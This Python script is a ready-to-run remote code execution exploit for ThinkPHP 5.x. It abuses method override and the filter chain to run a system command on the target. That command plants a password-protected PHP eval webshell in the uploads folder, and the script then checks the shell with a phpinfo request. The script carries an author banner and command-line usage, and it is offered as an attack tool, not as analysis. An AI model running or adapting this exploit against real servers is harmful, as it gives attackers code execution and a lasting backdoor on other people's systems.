#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ThinkPHP 5.x RCE Exploit (Method Override + Filter Chain)
ITCATK - Banner & Colored Output Edition
"""

import time
import sys
import requests

# ---------- 颜色定义 ----------
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def print_colored(text, color=Colors.WHITE, bold=False):
    prefix = Colors.BOLD if bold else ""
    print(f"{prefix}{color}{text}{Colors.RESET}")

def print_banner():
    banner = f"""
{Colors.CYAN}{Colors.BOLD}
    ██╗████████╗ ██████╗ █████╗ ████████╗██╗  ██╗
    ██║╚══██╔══╝██╔════╝██╔══██╗╚══██╔══╝██║ ██╔╝
    ██║   ██║   ██║     ███████║   ██║   █████╔╝ 
    ██║   ██║   ██║     ██╔══██║   ██║   ██╔═██╗ 
    ██║   ██║   ╚██████╗██║  ██║   ██║   ██║  ██╗
    ╚═╝   ╚═╝    ╚═════╝╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═╝
{Colors.RESET}
{Colors.YELLOW}        ThinkPHP 5.x RCE Exploit (ITCATK Ver.){Colors.RESET}
{Colors.WHITE}        Author: 朱智丘 | Banner: ITCATK  bypassed : url_route_must , disbale_debug{Colors.RESET}
"""
    print(banner)

class ThinkPHPRCEExploit:
    def __init__(self, host, port=8001, password='x', filename='upload_mission.php'):
        self.host = host
        self.port = port
        self.password = password
        self.filename = filename
        self.base_url = f"http://{host}:{port}"
        self.target_url = f"{self.base_url}/index.php?s=/api/v2/auth"
        self.webshell_path = f"/uploads/{self.filename}"
        self.webshell_url = f"{self.base_url}{self.webshell_path}"

    def generate_payload(self):
        """
        构建攻击载荷。
        使用普通参数 'c' 注入命令，确保 input() 无参调用时必然遍历到它。
        """
        # 修复：webshell 内容先不加转义符，交给 command 统一处理
        webshell_code = f"<?php @eval($_POST['{self.password}']);?^>"
        # Windows cmd 转义：用 ^ 转义 < > ?
        command = f"echo ^{webshell_code} > ./uploads/{self.filename}"

        payload = {
            '_method': '__construct',      # 触发变量覆盖
            'filter[]': 'system',          # 覆盖 filter 为 system
            'c': command,                  # 注入命令，此参数会被 input() 遍历并过滤
            'method': 'get'                # 用于路由匹配（如果你的路由要求 method 参数）
        }
        return payload

    def exploit(self):
        print_colored("[*] Starting exploitation...", Colors.BLUE, bold=True)
        print_colored(f"[+] Target: {self.target_url}", Colors.WHITE)
        print_colored(f"[+] Webshell path: {self.webshell_path}", Colors.WHITE)
        print_colored(f"[+] Password: {self.password}", Colors.WHITE)
        print_colored(f"[+] Filename: {self.filename}", Colors.WHITE)

        payload = self.generate_payload()
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:150.0) Gecko/20100101 Firefox/150.0',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Content-Type': 'application/x-www-form-urlencoded',
        }

        try:
            response = requests.post(self.target_url, data=payload, headers=headers, timeout=10)
            print_colored(f"[+] Request sent. Status: {response.status_code}", Colors.GREEN)
            print_colored("[*] Waiting for payload execution...", Colors.YELLOW)
            time.sleep(2)
            self.check_webshell()
        except requests.RequestException as e:
            print_colored(f"[-] Request failed: {e}", Colors.RED)

    def check_webshell(self):
        test_payload = {self.password: 'phpinfo();'}
        try:
            response = requests.post(self.webshell_url, data=test_payload, timeout=10)
            if 'phpinfo' in response.text.lower():
                print_colored(f"[+] Webshell is active!", Colors.GREEN, bold=True)
                print_colored(f"[+] URL: {self.webshell_url}", Colors.GREEN)
                print_colored(f"[+] Password: {self.password}", Colors.GREEN)
                print_colored("[+] Exploit successful!", Colors.GREEN, bold=True)
            else:
                print_colored("[-] Webshell check failed. No 'phpinfo' in response.", Colors.RED)
                print_colored(f"    Response preview: {response.text[:200]}", Colors.RED)
        except requests.RequestException as e:
            print_colored(f"[-] Webshell connection failed: {e}", Colors.RED)

def main():
    print_banner()

    if len(sys.argv) < 2:
        print_colored("Usage: python thinkphp_rce_exp.py <host> [port] [password] [filename]", Colors.YELLOW)
        print_colored("Example: python thinkphp_rce_exp.py 127.0.0.1 8001 x upload_mission.php", Colors.YELLOW)
        sys.exit(1)

    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 8001
    password = sys.argv[3] if len(sys.argv) > 3 else 'x'
    filename = sys.argv[4] if len(sys.argv) > 4 else 'upload_mission.php'

    exploit = ThinkPHPRCEExploit(host, port, password, filename)
    exploit.exploit()

if __name__ == "__main__":
    main()